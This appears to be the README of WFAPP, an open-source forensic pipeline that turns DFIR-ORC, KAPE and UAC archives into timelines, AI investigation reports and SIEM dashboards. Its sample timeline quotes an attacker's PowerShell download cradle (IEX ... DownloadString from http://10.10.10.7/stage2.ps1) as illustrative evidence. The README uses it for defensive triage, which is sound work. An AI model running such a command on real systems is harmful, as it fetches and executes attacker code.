<p align="center">
  <img src="./ressources/images/app.logo.jpeg" width="380" alt="WFAPP System Architecture">
</p>

<h1 align="center">WFAPP — Windows &amp; Linux Forensic Artifacts Parser Pipeline</h1>

<p align="center">
  <strong>Drop a DFIR-ORC, KAPE, or UAC archive — get triage-ready CSVs, a unified timeline, an AI investigation report, and live SIEM dashboards in minutes.</strong>
</p>

<p align="center">
  <img src="https://img.shields.io/badge/Python-3.12-blue?logo=python&logoColor=white" alt="Python 3.12">
  <img src="https://img.shields.io/badge/Docker-One--Command%20Setup-2496ED?logo=docker&logoColor=white" alt="Docker Supported">
  <img src="https://img.shields.io/badge/Windows-DFIR--ORC%20%7C%20KAPE-0078D6?logo=windows&logoColor=white" alt="Windows DFIR-ORC and KAPE">
  <img src="https://img.shields.io/badge/Linux-UAC%20Collector-FCC624?logo=linux&logoColor=black" alt="Linux UAC">
  <img src="https://img.shields.io/badge/SIEM-Wazuh%20%7C%20ELK%20via%20Vector-orange" alt="SIEM Wazuh and ELK">
  <img src="https://img.shields.io/badge/AI-Multi--Agent%20DuckDB%20Engine-7C3AED" alt="AI Engine">
  <img src="https://img.shields.io/badge/License-Apache%202.0-blue" alt="Apache 2.0">
</p>

---

**WFAPP** is a plug-and-play, low-memory forensic processing pipeline for incident responders and DFIR labs. It automates extraction, **DFIR-Ogre** (`folder` mode) orchestration, complementary Windows/Linux triage parsing, AI-optimized normalization, and optional **Vector** streaming into **Wazuh** or **Elasticsearch**.

```mermaid
flowchart LR
    A["1. Collect &amp; Drop<br/>DFIR-ORC / KAPE / UAC<br/>Web UI · Hot-Folder · API"] --> B["2. Stream &amp; Parse<br/>DFIR-Ogre + Standalone Parsers<br/>Low-RAM Yield Pipeline"]
    B --> C["3a. Human Triage<br/>Pipe CSVs + Unified Timeline<br/>parsed_for_human/"]
    B --> D["3b. AI Investigation<br/>Multi-Agent DuckDB Report<br/>parsed_for_ia/ + ai_report/"]
    B --> E["3c. SIEM Dashboards<br/>Vector ECS JSONL Stream<br/>Wazuh / ELK"]
```

> **Security Notice:** WFAPP is built for isolated DFIR labs and internal incident-response infrastructure. Do **not** expose the API or Web UI directly to the public internet.

---

## Table of Contents

- [Table of Contents](#table-of-contents)
- [Documentation](#documentation)
- [Quick Start (Just Run the Installer)](#quick-start-just-run-the-installer)
- [Visual Demo: What You Get Out of the Box](#visual-demo-what-you-get-out-of-the-box)
  - [1. Unified DFIR Web Portal](#1-unified-dfir-web-portal)
  - [2. Clean, Structured Results Per Machine](#2-clean-structured-results-per-machine)
  - [3. Instant CLI Triage (`ripgrep` \& Unified Timelines)](#3-instant-cli-triage-ripgrep--unified-timelines)
  - [4. Automated Multi-Agent AI Investigation (`AIEngine`)](#4-automated-multi-agent-ai-investigation-aiengine)
  - [5. Ready-to-Explore SIEM Dashboards (`Wazuh` / `ELK` via Vector)](#5-ready-to-explore-siem-dashboards-wazuh--elk-via-vector)
- [3 Effortless Ways to Feed Archives](#3-effortless-ways-to-feed-archives)
- [Supported Platforms \& Artifacts](#supported-platforms--artifacts)
- [Management CLI (`./wfapp.sh`)](#management-cli-wfappsh)
- [Architecture Overview](#architecture-overview)
- [Core Open-Source Tools](#core-open-source-tools)


---

## Documentation

- [Installation Guide](ressources/documentation/INSTALLATION_GUIDE.md) — System requirements, offline setup, `.env` reference
- [Web GUI Guide](ressources/documentation/GUI_GUIDE.md) — Walkthrough of Windows, Linux, AI Analyst & Collector views
- [Results Architecture Guide](ressources/documentation/RESULTS_GUIDE.md) — Complete output layout & `ripgrep` triage examples
- [DFIR AI Engine Guide](AIEngine/README.md) — Integrated & standalone deployment, MCP, OpenAI `/v1`, CLI
- [SIEM Configuration Guide](ressources/documentation/SIEM_CONFIGURATION_GUIDE.md) — Vector, Wazuh Indexer & Elasticsearch setup
- [DFIR-ORC Configuration Guide](ressources/documentation/ORC_CONFIGURATION_GUIDE.md) — Customizing `DFIR-Orc.exe` profiles
- [API Guide](ressources/documentation/API_GUIDE.md) — REST endpoints, authentication, and cURL automation
- [Developer & Plugin Guide](ressources/documentation/DEVELOPER_GUIDE.md) — Adding custom preprocessors, parsers, and postprocessors



---

## Quick Start (Just Run the Installer)

No manual service wiring required. One interactive script checks Docker, generates `.env` and secrets, configures volume permissions, lets you enable/skip optional **Vector SIEM** and **AI Engine** profiles, and brings the entire stack online (supports both **online** and **air-gapped offline** `images.tar.gz` deployments):

```bash
git clone https://github.com/youhgo/WFAPP.git
cd WFAPP
sudo ./install.sh
```

Once finished, the installer prints your portal URL (`https://wapp.localhost` by default) and generated admin credentials. Verify everything is healthy anytime with:

```bash
./wfapp.sh verify
```

<details>
<summary><strong>What <code>install.sh</code> sets up for you automatically (plus manual Docker Compose option)</strong></summary>

1. **Docker & Network**: Installs Docker/Compose on Debian/Ubuntu if missing (online mode) and creates `shared_sec_net`.
2. **Guided `.env` & Permissions**: Prompts for host, shared results directory (`depot/`, `work/`, `bulk_ingest/`), worker count, and GUI admin credentials, while auto-generating `SECRET_KEY`.
3. **Optional Profiles (`COMPOSE_PROFILES`)**: Toggle `wapp_vector` (Wazuh/ELK shipper) and `wapp_ai` (embedded DFIR AI Engine) during setup—or leave both off for pure local CSV/JSONL parsing.
4. **Offline Mode**: If `images.tar.gz` or `images.tar` is present next to `install.sh`, images are loaded locally with zero internet access.

**Prefer manual setup?**
```bash
cp .env.exemple .env
docker network create shared_sec_net
docker compose up --build -d
```

</details>

---

## Visual Demo: What You Get Out of the Box

### 1. Unified DFIR Web Portal

Upload Windows (**DFIR-ORC** / **KAPE**) or Linux (**UAC**) archives via drag-and-drop, pick presets or individual parsers with hover descriptions, monitor live progress bars and streaming worker logs, or download pre-configured collectors directly from the portal.

<table>
  <tr>
    <td width="50%" valign="top">
      <img src="./ressources/images/mainGui.png" alt="WFAPP Dashboard" width="100%">
      <p align="center"><strong>1. Drag-and-Drop Submission &amp; Modular Parsers</strong><br><sub>Select presets, toggle specific artifacts, or drop a custom <code>ogre.yaml</code>. Dedicated tabs handle Windows (ORC/KAPE), Linux (UAC), and AI Analysis.</sub></p>
    </td>
    <td width="50%" valign="top">
      <img src="./ressources/images/download_orcx.png" alt="Pre-packaged Collectors" width="100%">
      <p align="center"><strong>2. Ready-to-Deploy Collectors (ORC &amp; UAC)</strong><br><sub>Download <code>DFIR-Orc.exe</code> (Classic, Offline, WMemory) and <code>uac.zip</code> with copy-paste PowerShell/CLI deployment snippets.</sub></p>
    </td>
  </tr>
  <tr>
    <td width="50%" valign="top">
      <img src="./ressources/images/tasks_status.png" alt="Running Tasks Progress" width="100%">
      <p align="center"><strong>3. Real-Time Pipeline Tracking</strong><br><sub>Monitor Celery worker queues, live stage progress, and cancel stalled jobs cleanly from the dashboard.</sub></p>
    </td>
    <td width="50%" valign="top">
      <img src="./ressources/images/log_viewer.png" alt="Live Worker Logs" width="100%">
      <p align="center"><strong>4. Streaming Execution Logs</strong><br><sub>Inspect every preprocessor, DFIR-Ogre run, and parser step in real time with auto-scroll.</sub></p>
    </td>
  </tr>
</table>

<details>
<summary><strong>Portal Authentication &amp; Built-in API Key Management</strong></summary>

<p align="center">
  <img src="./ressources/images/user_management.png" alt="Users and API Keys Management" width="85%">
</p>

Each user gets a personal `X-API-Key` with ready-to-copy `cURL` examples, alongside an interactive `/api-docs` page and role-based user administration.

</details>

---

### 2. Clean, Structured Results Per Machine

Every processed archive lands in a self-contained workspace under `<SHARED_FOLDER_PATH>/work/<case_name>/<machine_name>_<timestamp>/`:

```text
parsed/
├── parsed_for_human/        # Pipe-delimited (|) CSVs + unified timeline (small_timeline.csv / uac_unified_timeline.csv)
├── parsed_for_ia/           # AI & DuckDB-ready bundle (host_summary.json, high_signal_timeline.jsonl, artifacts/*.jsonl)
├── ai_report/               # Multi-agent investigation report (dfir_ai_report.md & dfir_ai_report.json)
├── ogre_results/            # Raw DFIR-Ogre JSONL outputs & execution logs (Windows)
├── live_response/           # Preserved UAC live_response/ tree (Linux)
├── timeline/                # Native DFIR-Ogre timeline or SIEM-ready <machine>.timeline.csv
└── siemIngestion/           # Normalized ECS JSONL streams tailed by Vector (vector_export_wazuh.jsonl / _elk.jsonl)
```

---

### 3. Instant CLI Triage (`ripgrep` & Unified Timelines)

All human-readable outputs use clean pipe-delimited (`|`) CSVs—no bloated nested JSON when you just want answers fast. Pivot across every timestamped artifact in `small_timeline.csv` (Windows) or `uac_unified_timeline.csv` (Linux) with a single `rg` command:

```bash
rg -i "mimikatz|7045|powershell|10\.10\.10\.7" parsed_for_human/small_timeline.csv
```

**Example output (`DATE|TIME|ArtifactType|Details`):**
```text
2026-01-07|03:41:12|user_logon_id4624|LogonType=10 User=CORP\svc_backup SourceIP=10.10.10.7
2026-01-07|03:42:05|powershell_console_history|User=svc_backup Cmd=IEX (New-Object Net.WebClient).DownloadString('http://10.10.10.7/stage2.ps1')
2026-01-07|03:42:19|new_service_id7045|ServiceName=WinSvcHelper ImagePath=C:\ProgramData\helper.exe Account=LocalSystem
2026-01-07|03:43:01|ogre_prefetch|Executable=HELPER.EXE RunCount=1 Path=C:\PROGRAMDATA\HELPER.EXE
```

---

### 4. Automated Multi-Agent AI Investigation (`AIEngine`)

When enabled (embedded via `wapp_ai` or standalone on a remote GPU server over NFS/SMB), **AIEngine** runs a 3-stage DuckDB-backed multi-agent investigation over `parsed_for_ia/` and generates `parsed/ai_report/dfir_ai_report.md`:

```mermaid
flowchart LR
    S0["parsed_for_ia/<br/>DuckDB + JSONL"] --> S1A["Triage &amp; Context"]
    S0 --> S1B["Persistence &amp; Privs"]
    S0 --> S1C["Execution &amp; Activity"]
    S0 --> S1D["Auth &amp; Network"]
    S1A & S1B & S1C & S1D --> S2["Timeline Pivot Agent<br/>Cross-Artifact Correlation"]
    S2 --> S3["Lead Incident Commander<br/>dfir_ai_report.md + .json"]
```

**What the generated report (`dfir_ai_report.md`) looks like:**
```markdown
## 1. Executive Summary & Verdict
- **Verdict:** Compromised (High Confidence)
- **Summary:** Remote RDP/network logon (`CORP\svc_backup` from `10.10.10.7`) followed within 67 seconds by a staged PowerShell download (`powershell_console_history`), malicious service installation (`Event ID 7045: WinSvcHelper`), and execution from `C:\ProgramData\helper.exe` (`ogre_prefetch`).

## 2. Key Findings (Evidence-Backed)
- **Persistence:** `new_service_id7045.csv` @ `2026-01-07 03:42:19` — Service `WinSvcHelper` registered outside `System32` (`C:\ProgramData\helper.exe`).
- **Execution:** `powershell_console_history.csv` @ `03:42:05` & `ogre_prefetch.csv` @ `03:43:01` — Staged payload execution.
- **Auth & Network:** `user_logon_id4624.csv` @ `03:41:12` — Lateral logon from `10.10.10.7`.

## 3. Correlated Timeline | 4. MITRE ATT&CK (`T1059.001`, `T1543.003`, `T1021.001`) | 5. Remediation
```

- Works with **any OpenAI-compatible endpoint** (**Ollama**, **vLLM**, **LM Studio**, **OpenAI**, **Gemini**).
- Also includes an **interactive DFIR Chat** in the Web UI, an **OpenAI `/v1` server** (for Open WebUI), an **MCP server** (Claude Desktop, Cursor, Antigravity), and a **standalone CLI**. See [AIEngine/README.md](AIEngine/README.md).

---

### 5. Ready-to-Explore SIEM Dashboards (`Wazuh` / `ELK` via Vector)

Enable the `vector` profile during `install.sh` and WFAPP streams normalized ECS events directly to **Wazuh Indexer** or **Elasticsearch** (`wapp_<case>_<machine>_<category>` and `lapp_<case>_<machine>_timeline`). Import the included dashboard template (`ressources/wazuh_dashboards/export.ndjson`) to immediately visualize logons, privilege escalation (`4672`), local/remote RDP, and timelines:

<p align="center">
  <img src="./ressources/images/dashboard.png" alt="Wazuh SIEM Dashboard populated by WFAPP" width="95%">
</p>

---

## 3 Effortless Ways to Feed Archives

| Method | Best For | How It Works |
| :--- | :--- | :--- |
| **Web UI** | Interactive triage | Drag & drop `.7z`/`.zip`/`.tar.gz` into the dashboard, pick presets, watch live logs. |
| **Bulk Hot-Folder** | High-volume DFIR drops | Copy archives into `bulk_ingest/<CASE_NAME>/` — `wapp_watcher` auto-queues tasks and moves inputs to `_processed/`. Or trigger manually: `./wfapp.sh ingest -c MY_CASE` |
| **REST API** | SOAR / scripted pipelines | `POST /api/parse/parse_ogre` or `/api/parse/parse_uac` with `X-API-Key` (see `/api-docs`). |

---

## Supported Platforms & Artifacts

| Platform | Accepted Inputs | Key Artifacts Extracted & Normalized |
| :--- | :--- | :--- |
| **Windows** (`WAPP_MODULE`) | **DFIR-ORC** (`.7z`/`.zip`, password-protected supported), **KAPE / Raw Folders** | **EVTX** (`4624`, `4625`, `4672`, `4688`, `7045`, RDP, PowerShell, WMI, TaskScheduler, BITS, Defender), **Registry Hives & Amcache** (Services, Autoruns, ShimCache, BAM/DAM, Shellbags), **`$MFT`** (MACB), **`$UsnJrnl`** (`$J`) & **VSS**, **Prefetch**, **LNK & JumpLists**, **SRUM**, **Web History**, **Sysinternals** (`Autoruns`, `Listdlls`, `Handle`, `PsService`, `Tcpvcon`), **Netstat**, **Task XMLs**, **PowerShell `ConsoleHost_history`**, **Defender `MPLog`/`MPDetection`**, **AD Computers** |
| **Linux / Unix** (`LAPP_MODULE`) | **UAC** (`.tar.gz`, `.tgz`, `.tar`, `.zip`) | **`bodyfile.txt`** (MACB), **`/var/log/*`** (`auth.log`, `syslog`, `kern.log`, `audit.log`, `wtmp`/`btmp`, `dpkg`/`apt`), optional **`journald`**, **Persistence** (`systemd`, `cron`/`at`, shell RC, SSH/PAM/sudo, LKM/`lsmod`, eBPF, hidden PIDs, `core_pattern`, `udev`, `ld.so.preload`, XDG, container/package hooks), **Shell Histories & `known_hosts`**, **Network** (`ss`, `lsof`, `ip`, `iptables`/`nftables`/`ufw`), **Processes**, **`env`/`sysctl`**, **Packages** & **`live_response/`** |

---

## Management CLI (`./wfapp.sh`)

Manage the entire stack without remembering Docker Compose flags:

```bash
./wfapp.sh status          # Check running containers
./wfapp.sh verify          # End-to-end health check (API, Redis, shared dirs, bulk folder)
./wfapp.sh logs wapp_worker # Tail live parser worker logs
./wfapp.sh scale 3         # Scale up parallel parsing workers
./wfapp.sh ingest          # Manually trigger a bulk hot-folder scan
./wfapp.sh restart         # Restart all services
```

---

## Architecture Overview

<details>
<summary><strong>Click to expand repository &amp; pipeline module layout</strong></summary>

```text
APPEngine/
├── ai_export.py                    # Generates parsed/parsed_for_ia/ (DuckDB/AI bundle) for WAPP & LAPP
├── tasks.py                        # Celery entrypoints (parse_orc / parse_uac)
├── WAPP_MODULE/
│   ├── WindowsForensicArtefactParser.py
│   ├── preprocessors/              # ExtractPreProcessor, RestorePreProcessor, OgrePreProcessor, RenamePreProcessor, CleanRegexPreProcessor
│   ├── modules/
│   │   ├── ogre/                   # ogre_evtx, ogre_hive, ogre_mft, ogre_disk, ogre_process, ogre_lnk, ogre_prefetch, ogre_srum, ogre_webhistory, ogre_systeminfo, ogre_pipeline
│   │   └── standalone/             # process, network, system_info, scripts, forensic_extras
│   ├── parsers/
│   │   ├── ogre/                   # Streaming JSONL -> CSV parsers for DFIR-Ogre outputs
│   │   ├── standalone/             # Network, Process, SystemInfo, ForensicExtras raw parsers
│   │   └── elk_parsers/            # ECS normalizers for SIEM shipping (evtx, registry, lnk, prefetch, network, disk, processes, systeminfo)
│   └── postprocessors/
│       ├── common/                 # CreateTimelinePostProcessor (small_timeline.csv), CleanDuplicatesPostProcessor, AiExportPostProcessor
│       ├── ogre/                   # OgreTimelinePostProcessor (ORC-only dfir-ogre timeline)
│       └── siem/                   # WazuhPostProcessor, ElkPostProcessor
└── LAPP_MODULE/
    ├── LinuxForensicArtefactParser.py
    ├── modules/                    # bodyfile, uac_systeminfo, uac_process, uac_network, uac_history, uac_logs, uac_persistence, uac_packages
    ├── parsers/                    # Streaming UAC parsers
    └── postprocessors/             # UacTimelineBuilder (unified timeline + *.timeline.csv SIEM export)

AIEngine/                           # Optional & standalone-capable Multi-Agent DFIR Engine
├── agents.py / agent_runner.py     # 3-stage specialist orchestrator & tool-calling loop
├── dfir_tools.py                   # Read-only DuckDB / JSONL / CSV analytical toolbox
├── llm_client.py                   # OpenAI-compatible HTTP client (Ollama, vLLM, Gemini, OpenAI)
├── tasks.py                        # Celery worker (queue="ai") for integrated WFAPP mode
└── server.py / cli.py / mcp_server.py # Standalone Web UI, CLI, OpenAI /v1 & MCP/OpenAPI server
```

</details>


---

## Core Open-Source Tools

- [DFIR-Ogre](https://github.com/ANSSI-FR/dfir-ogre) & [dfir-ogre-plugin-windows](https://github.com/ANSSI-FR/dfir-ogre-plugin-windows) (ANSSI)
- [DFIR-ORC](https://github.com/DFIR-ORC) (ANSSI)
- [UAC (Unix-like Artifacts Collector)](https://github.com/tclahr/uac)
- [Vector](https://vector.dev/) (SIEM streaming pipeline)
